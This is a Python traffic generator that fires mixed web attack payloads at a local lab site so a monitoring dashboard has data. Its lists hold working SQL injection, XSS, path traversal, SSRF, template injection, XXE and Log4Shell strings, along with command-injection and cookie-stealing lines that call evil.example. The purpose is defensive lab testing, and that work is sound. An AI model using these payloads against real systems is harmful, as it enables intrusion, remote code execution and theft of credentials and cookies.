"""Keep the local lab busy: a burst of mixed attacks, a rest, again. Only for the lab site this repo runs (deploy/lab).

    python3 deploy/lab/attack_loop.py                   # http://127.0.0.1:8099, 20 s rests, forever
    python3 deploy/lab/attack_loop.py --rest 10 --burst 40 --rounds 5

Each burst picks attacks across many types, sends them with different tools' user agents and from different made-up client addresses
(X-Forwarded-For), so the dashboard has sources, types and assets to show. Ctrl-C stops it.
"""

import argparse
import collections
import json
import random
import time
import urllib.error
import urllib.parse
import urllib.request

ATTACKS = {
    "SQL injection": [
        "/?id=1' OR '1'='1", "/?id=1 UNION SELECT username,password FROM users--", "/?id=1; DROP TABLE users--",
        "/?q=1' AND SLEEP(5)--", "/?user=admin'--", "/?id=1' AND 1=CONVERT(int,(SELECT @@version))--",
        "/products?cat=1' ORDER BY 10--", "/?id=1 AND extractvalue(1,concat(0x7e,(SELECT database())))",
        "/search?q=' UNION ALL SELECT NULL,table_name FROM information_schema.tables--",
    ],
    "Cross-site scripting": [
        "/?q=<script>alert(1)</script>", "/?q=<img src=x onerror=alert(document.cookie)>", "/?q=<svg/onload=alert(1)>",
        "/?q=\"><iframe src=javascript:alert(1)>", "/?name=<body onload=alert('x')>", "/?q=<details open ontoggle=alert(1)>",
        "/?redirect=javascript:alert(document.domain)",
    ],
    "Path traversal": [
        "/?file=../../../../etc/passwd", "/?file=..%2f..%2f..%2f..%2fetc%2fshadow", "/?page=....//....//....//etc/passwd",
        "/?file=/proc/self/environ", "/static/..%c0%af..%c0%afetc/passwd", "/?doc=..\\..\\..\\windows\\win.ini",
    ],
    "Command injection": [
        "/?cmd=;cat /etc/passwd", "/?cmd=|id", "/?cmd=$(whoami)", "/?host=127.0.0.1;wget http://evil.example/x.sh",
        "/?ip=8.8.8.8 && curl evil.example|sh", "/cgi-bin/;cat /etc/passwd", "/?exec=`uname -a`",
    ],
    "Log4Shell": [
        "/?x=${jndi:ldap://evil.example/a}", "/?x=${${lower:j}ndi:${lower:l}dap://evil.example/b}", "/?x=${jndi:rmi://evil.example/c}",
    ],
    "SSRF": [
        "/?url=http://169.254.169.254/latest/meta-data/", "/?url=file:///etc/passwd", "/?fetch=gopher://127.0.0.1:6379/_FLUSHALL",
        "/?url=http://metadata.google.internal/computeMetadata/v1/",
    ],
    "Template injection": ["/?tpl={{7*7}}", "/?tpl=${7*7}", "/?name={{config.__class__.__init__.__globals__['os'].popen('id').read()}}"],
    "Scanning": ["/wp-admin/install.php", "/.env", "/.git/config", "/phpmyadmin/index.php", "/server-status", "/actuator/env", "/backup.sql"],
    "PHP injection": ["/?q=<?php system($_GET['c']); ?>", "/index.php?page=php://filter/convert.base64-encode/resource=index"],
}
BODIES = {
    "SQL injection": "username=admin' OR 1=1--&password=x",
    "Cross-site scripting": "comment=<script>fetch('//evil.example?c='+document.cookie)</script>",
    "Log4Shell": '{"q":"${jndi:ldap://evil.example/a}"}',
    "XML external entity": '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>',
    "Command injection": "host=127.0.0.1;cat /etc/passwd",
}
AGENTS = ["curl/8.4.0", "sqlmap/1.7.11#stable", "Nikto/2.5.0", "python-requests/2.32.3", "Mozilla/5.0 (Windows NT 10.0) Chrome/126",
          "masscan/1.3", "Go-http-client/1.1", "nuclei/3.2"]
SOURCES = ["203.0.113.7", "198.51.100.23", "192.0.2.55", "203.0.113.88", "198.51.100.140", "192.0.2.201"]  # documentation ranges


def url_of(base, target):
    path, _, query = target.partition("?")
    quoted = urllib.parse.quote(path, safe="/;%\\")
    return base + quoted + ("?" + urllib.parse.quote(query, safe="=&%") if query else "")


def send(base, method, target, body=None):
    request = urllib.request.Request(url_of(base, target), data=body.encode() if body else None, method=method, headers={
        "User-Agent": random.choice(AGENTS), "X-Forwarded-For": random.choice(SOURCES),
        **({"Content-Type": "application/xml" if body.startswith("<?xml") else "application/json" if body.startswith("{") else "application/x-www-form-urlencoded"} if body else {}),
    })
    try:
        with urllib.request.urlopen(request, timeout=10) as answer:
            return answer.status
    except urllib.error.HTTPError as error:
        return error.code
    except Exception:  # noqa: BLE001  the lab is down or slow: count it and move on
        return "no answer"


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--url", default="http://127.0.0.1:8099")
    parser.add_argument("--rest", type=float, default=20)
    parser.add_argument("--burst", type=int, default=30)
    parser.add_argument("--rounds", type=int, default=0, help="0: forever")
    args = parser.parse_args()
    base = args.url.rstrip("/")
    total = collections.Counter()
    round_no = 0
    while not args.rounds or round_no < args.rounds:
        round_no += 1
        seen, kinds = collections.Counter(), collections.Counter()
        for _ in range(args.burst):
            if random.random() < 0.2:
                kind = random.choice(list(BODIES))
                status = send(base, "POST", random.choice(["/login", "/api/comments", "/upload"]), BODIES[kind])
            else:
                kind = random.choice(list(ATTACKS))
                status = send(base, "GET", random.choice(ATTACKS[kind]))
            seen[status] += 1
            kinds[kind] += 1
            time.sleep(random.uniform(0.05, 0.3))
        total.update(seen)
        print(json.dumps({"round": round_no, "at": time.strftime("%H:%M:%S"), "answers": dict(seen), "types": dict(kinds), "all_so_far": dict(total)}), flush=True)
        time.sleep(args.rest)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        pass
